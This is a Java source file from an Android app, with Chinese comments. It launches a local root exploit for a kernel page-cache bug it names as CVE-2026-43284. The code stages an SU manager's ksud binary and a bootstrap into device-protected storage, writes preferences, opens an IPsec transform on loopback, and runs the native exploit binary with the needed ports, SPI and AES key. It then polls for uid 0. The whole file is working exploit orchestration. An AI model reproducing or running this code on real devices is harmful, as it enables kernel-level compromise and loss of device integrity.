package com.lyu323.temproot;

import android.content.Context;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.os.Build;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.nio.file.Files;
import java.nio.file.StandardCopyOption;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;

/**
 * v9 核心：完全在本 App 进程内跑上游 DirtyFragX / DirtyFrag 的
 * CVE-2026-43284 页缓存链，不需要 ADB 权限、不匹配对、不需要 Shizuku、不需要 root。
 *
 * 与上游 ExploitRunner.java 逐行对齐：
 *   /dev/df 互斥检查 → persist.log.tag 检查 → nativeLibraryDir/libdfroot.so
 *   → 从 SU 管理器取 libksud.so + 本 APK 的 libbootstrap.so，stage 到
 *     /data/user_de/0/df.root/（LKM 的 UMH 与 bootstrap.c 硬编码此路径）
 *   → 写 device-protected shared_prefs/dfroot.xml 的 su_manager
 *   → IpSecManager 建 AES-CBC transform（发包期间保持打开）
 *   → ProcessBuilder 执行 libdfroot.so 带 --encap-port/--sender-port/--spi/--aes-key
 *   → 逐行回传 exploit 日志、轮询 /dev/dfm* markers 与 su 是否出现
 *
 * 关键：APK 包名必须是 df.root（与上游一致），否则 LKM 找不到 bootstrap 与 prefs。
 */
public class LocalRoot {

    public interface Log { void onLog(String s); }

    private static final String[] MANAGERS = {
            "com.sukisu.ultra", "com.resukisu.resukisu", "me.weishu.kernelsu",
            "com.rifsxd.ksunext", "com.rifsxd.kernelsu", "io.github.kernelsu.next",
            "me.bmax.apatch", "me.garfieldhan.apatch.next", "com.sukisu.nova",
            "io.github.huskydg.magisk", "com.topjohnwu.magisk", "io.github.vvb2060.magisk"
    };
    private static final String[] SKIP_KSUD = {"libadbroot.so", "libkernelsu.so", "libkptools.so"};

    private final Context ctx;
    private final Log cb;
    public LocalRoot(Context c, Log l) { ctx = c; cb = l; }
    private void say(String s) { if (cb != null) try { cb.onLog(s); } catch (Throwable ignored) {} }

    public String[] status() {
        File nl = new File(ctx.getApplicationInfo().nativeLibraryDir == null ? "" : ctx.getApplicationInfo().nativeLibraryDir);
        return new String[]{
                "APK 包名：" + ctx.getPackageName() + (ctx.getPackageName().equals("df.root") ? "（与上游 LKM/bootstrap 路径一致）" : "（注意：上游硬编码 df.root）"),
                "nativeLibraryDir：" + nl.getAbsolutePath(),
                "libdfroot.so：" + (new File(nl, "libdfroot.so").isFile() ? "✔ 可执行" : "✘ 缺失"),
                "libbootstrap.so：" + (new File(nl, "libbootstrap.so").isFile() ? "✔ 可执行" : "✘ 缺失"),
                "SU 管理器：" + (findManager() == null ? "✘ 未找到（需自带 libksud.so 的管理器）" : "✔ " + findManager()),
                "/dev/df：" + (new File("/dev/df").exists() ? "已存在（本次启动已触发过 hook，需重启后再跑一次）" : "空闲"),
                "ADB 权限：不需要（本链在 App 进程内完成）"
        };
    }

    /** 找已安装且自带 libksud.so 的 SU 管理器 */
    public String findManager() {
        PackageManager pm = ctx.getPackageManager();
        for (String p : MANAGERS) {
            try {
                ApplicationInfo a = pm.getApplicationInfo(p, 0);
                if (ksudLib(a) != null) return p;
            } catch (Throwable ignored) {}
        }
        return null;
    }

    private File ksudLib(ApplicationInfo app) {
        if (app == null || app.nativeLibraryDir == null) return null;
        File dir = new File(app.nativeLibraryDir);
        File direct = new File(dir, "libksud.so");
        if (direct.isFile()) return direct;
        File[] fs = dir.listFiles(new java.io.FilenameFilter() {
            public boolean accept(java.io.File d, String n) { return n.endsWith(".so"); }
        });
        if (fs == null) return null;
        File best = null; long sz = 0;
        for (File f : fs) {
            boolean skip = false;
            for (String s : SKIP_KSUD) if (f.getName().equals(s)) skip = true;
            if (skip || f.length() < 512 * 1024) continue;
            if (f.length() > sz) { sz = f.length(); best = f; }
        }
        return best;
    }

    private static String hex(byte[] b) {
        StringBuilder s = new StringBuilder();
        for (byte x : b) s.append(String.format("%02x", x & 0xff));
        return s.toString();
    }
    private static Method m(Class<?> c, String n, Class<?>... p) throws Exception { return c.getMethod(n, p); }

    private String sysProp(String key, String def) {
        try {
            return (String) Class.forName("android.os.SystemProperties")
                    .getMethod("get", String.class, String.class).invoke(null, key, def);
        } catch (Throwable t) { return def; }
    }

    /** stage 到 device-protected 存储（LKM 的 UMH 与 bootstrap.c 读取的路径） */
    /** API 24+，编译 SDK 为 23，故反射 */
    private Context de() {
        if (Build.VERSION.SDK_INT < 24) return ctx;
        try {
            return (Context) Context.class.getMethod("createDeviceProtectedStorageContext").invoke(ctx);
        } catch (Throwable t) { return ctx; }
    }

    private boolean stage(File src, String name) {
        try {
            Context de = de();
            File dest = new File(de.getFilesDir().getParentFile(), name);
            if (Build.VERSION.SDK_INT >= 26)
                Files.copy(src.toPath(), dest.toPath(), StandardCopyOption.REPLACE_EXISTING);
            else {
                InputStream in = new java.io.FileInputStream(src);
                FileOutputStream out = new FileOutputStream(dest);
                byte[] b = new byte[65536]; int n;
                while ((n = in.read(b)) > 0) out.write(b, 0, n);
                in.close(); out.close();
            }
            boolean ok = dest.setExecutable(true, false);
            say("[本地链] stage " + name + " → " + dest.getAbsolutePath()
                    + " (" + dest.length() + "B, exec=" + ok + ")");
            return ok;
        } catch (Throwable t) {
            say("[本地链] stage " + name + " 失败：" + t);
            return false;
        }
    }

    /** 写 bootstrap.c 需要的 /data/user_de/0/df.root/shared_prefs/dfroot.xml */
    private boolean writePrefs(String manager) {
        try {
            Context de = de();
            android.content.SharedPreferences sp = de.getSharedPreferences("dfroot", Context.MODE_PRIVATE);
            sp.edit().putString("su_manager", manager)
                    .putBoolean("soft_reboot", false)
                    .putBoolean("disable_modules", true).commit();
            File f = new File(de.getFilesDir().getParentFile(), "shared_prefs/dfroot.xml");
            say("[本地链] 偏好已写 " + f.getAbsolutePath() + " → su_manager=" + manager
                    + "（bootstrap.c 从此处读取）");
            return f.isFile();
        } catch (Throwable t) { say("[本地链] 偏好写入失败：" + t); return false; }
    }

    /** 主入口：不需要任何 shell 通道 */
    public boolean run() {
        say("=== 本地提权链启动（无需 ADB / 无线调试 / Shizuku / root）===");
        if (RootBridge.hasRoot()) { say("✔ 本机已有 root，无需 exploit"); return true; }
        if (new File("/dev/df").exists()) {
            say("✘ /dev/df 已存在：libc++ hook 本次启动已触发过且互斥未释放。"
                    + "上游明确说明第二次运行不可能成功，请重启手机后只跑一次。");
            return false;
        }
        String tag = sysProp("persist.log.tag", "");
        if (!tag.isEmpty() && Character.toUpperCase(tag.charAt(0)) == 'S') {
            say("✘ 开发者选项里「日志缓冲区大小」被设为关闭，上游要求改成任意非 Off 值再重试。");
            return false;
        }
        File nl = new File(ctx.getApplicationInfo().nativeLibraryDir == null ? "" : ctx.getApplicationInfo().nativeLibraryDir);
        File bin = new File(nl, "libdfroot.so");
        File boot = new File(nl, "libbootstrap.so");
        if (!bin.isFile()) { say("✘ nativeLibraryDir 缺少 libdfroot.so（请用本版完整 APK 安装）"); return false; }
        String manager = findManager();
        if (manager == null) {
            say("✘ 未找到自带 libksud.so 的 SU 管理器。上游 DirtyFragX/DirtyFrag 同样要求先装"
                    + " KernelSU / KernelSU Next / SukiSU / APatch 之一（ksud 由管理器提供）。");
            return false;
        }
        ApplicationInfo ai;
        try { ai = ctx.getPackageManager().getApplicationInfo(manager, 0); }
        catch (Throwable t) { say("✘ 管理器信息读取失败"); return false; }
        File ksud = ksudLib(ai);
        say("[本地链] 管理器 " + manager + "，ksud 源 " + (ksud == null ? "无" : ksud.getName())
                + " · 载荷 " + bin.getAbsolutePath());
        if (ksud == null || !stage(ksud, "ksud") || !stage(boot, "bootstrap") || !writePrefs(manager)) {
            say("✘ 前置 stage 失败，链路中止"); return false;
        }

        Object encap = null, spiObj = null, transform = null;
        DatagramSocket ds = null;
        try {
            Class<?> cm = Class.forName("android.net.IpSecManager");
            Class<?> ca = Class.forName("android.net.IpSecAlgorithm");
            Class<?> cbldr = Class.forName("android.net.IpSecTransform$Builder");
            Object mgr = ctx.getSystemService("ipsec");
            if (mgr == null) { say("✘ IpSecManager 不可用（需 Android 9+）"); return false; }
            encap = m(cm, "openUdpEncapsulationSocket").invoke(mgr);
            InetAddress loop = InetAddress.getByName("127.0.0.1");
            spiObj = m(cm, "allocateSecurityParameterIndex", InetAddress.class).invoke(mgr, loop);
            int encapPort = (Integer) m(encap.getClass(), "getPort").invoke(encap);
            int spi = (Integer) m(spiObj.getClass(), "getSpi").invoke(spiObj);
            byte[] aes = new byte[32]; new SecureRandom().nextBytes(aes);
            ds = new DatagramSocket(0);
            int senderPort = ds.getLocalPort();
            ds.close(); ds = null;

            Constructor<?> ac = ca.getConstructor(String.class, byte[].class);
            Object algObj = ac.newInstance(ca.getField("CRYPT_AES_CBC").get(null), aes);
            Constructor<?> bc = cbldr.getConstructor(Context.class);
            Object b = bc.newInstance(ctx);
            m(cbldr, "setEncryption", ca).invoke(b, algObj);
            m(cbldr, "setIpv4Encapsulation", encap.getClass(), int.class).invoke(b, encap, senderPort);
            transform = m(cbldr, "buildTransportModeTransform", InetAddress.class, spiObj.getClass())
                    .invoke(b, loop, spiObj);
            say("[本地链] IpSecTransform 就绪 encap=" + encapPort + " spi=" + Integer.toUnsignedString(spi)
                    + " sender=" + senderPort + "（发包期间保持打开）");

            List<String> cmd = new ArrayList<String>(Arrays.asList(
                    bin.getAbsolutePath(), "--encap-port", String.valueOf(encapPort),
                    "--sender-port", String.valueOf(senderPort),
                    "--spi", Integer.toUnsignedString(spi), "--aes-key", hex(aes)));
            say("[本地链] $ " + bin.getName() + " --encap-port … --aes-key …（App 进程内 ProcessBuilder）");
            ProcessBuilder pb = new ProcessBuilder(cmd);
            pb.redirectErrorStream(true);
            final Process p = pb.start();
            final StringBuilder out = new StringBuilder();
            Thread reader = new Thread(new Runnable() {
                public void run() {
                    BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                    try {
                        String l;
                        while ((l = r.readLine()) != null) { say("[exp] " + l); out.append(l).append('\n'); }
                    } catch (Throwable ignored) {}
                }
            }, "exp-reader");
            reader.start();
            // 上游窗口 70~100 秒，边跑边轮询 su 与 marker
            long end = System.currentTimeMillis() + 100000;
            boolean rooted = false;
            int lastMarker = -1;
            String[] markers = {"/dev/df", "/dev/dfm0", "/dev/dfm1", "/dev/dfm2", "/dev/dfm3",
                    "/dev/dfm5", "/dev/dfm6", "/dev/dfme0", "/dev/dfme2"};
            String[] mtext = {"libc++ hook 已加载自定义模块", "内核模块：启动 bootstrap", "bootstrap：读取偏好",
                    "bootstrap：设置分区只读", "bootstrap：禁用模块", "bootstrap：启动 su daemon",
                    "ksud 启动成功", "bootstrap：读取偏好失败", "ksud 非零退出"};
            while (System.currentTimeMillis() < end) {
                if (RootBridge.hasRoot()) { rooted = true; break; }
                for (int i = 0; i < markers.length; i++) {
                    if (new File(markers[i]).exists() && i > lastMarker) {
                        lastMarker = i; say("[本地链] ● " + mtext[i]);
                    }
                }
                try { p.exitValue(); break; } catch (IllegalThreadStateException ignored) {}
                try { Thread.sleep(1000); } catch (Exception ignored) {}
            }
            try { reader.join(2000); } catch (Exception ignored) {}
            int rc;
            try { rc = p.exitValue(); } catch (Throwable t) { p.destroy(); rc = -1; }
            say("[本地链] 载荷退出码 " + rc + "；root=" + rooted
                    + (out.length() == 0 ? "（无输出，检查 kmsg/logcat）" : ""));
            if (rooted) { say("✔ 已检测到 uid=0，临时 root 达成"); return true; }
            say("○ 未拿到 root。上游 FAQ：内核过新 / 厂商回合了官方缓解 / 6.1 意外缓解都会 patching failed，"
                    + "没有修复；也可能 LKM 已加载但 ksud 未启动，看上面 marker 定位到哪一步。");
            return false;
        } catch (Throwable t) {
            say("✘ 本地链异常：" + t.getClass().getSimpleName() + " " + t.getMessage());
            return false;
        } finally {
            if (ds != null) try { ds.close(); } catch (Throwable ignored) {}
            if (transform != null) try { m(transform.getClass(), "close").invoke(transform); } catch (Throwable ignored) {}
            if (spiObj != null) try { m(spiObj.getClass(), "close").invoke(spiObj); } catch (Throwable ignored) {}
            if (encap != null) try { m(encap.getClass(), "close").invoke(encap); } catch (Throwable ignored) {}
        }
    }
}
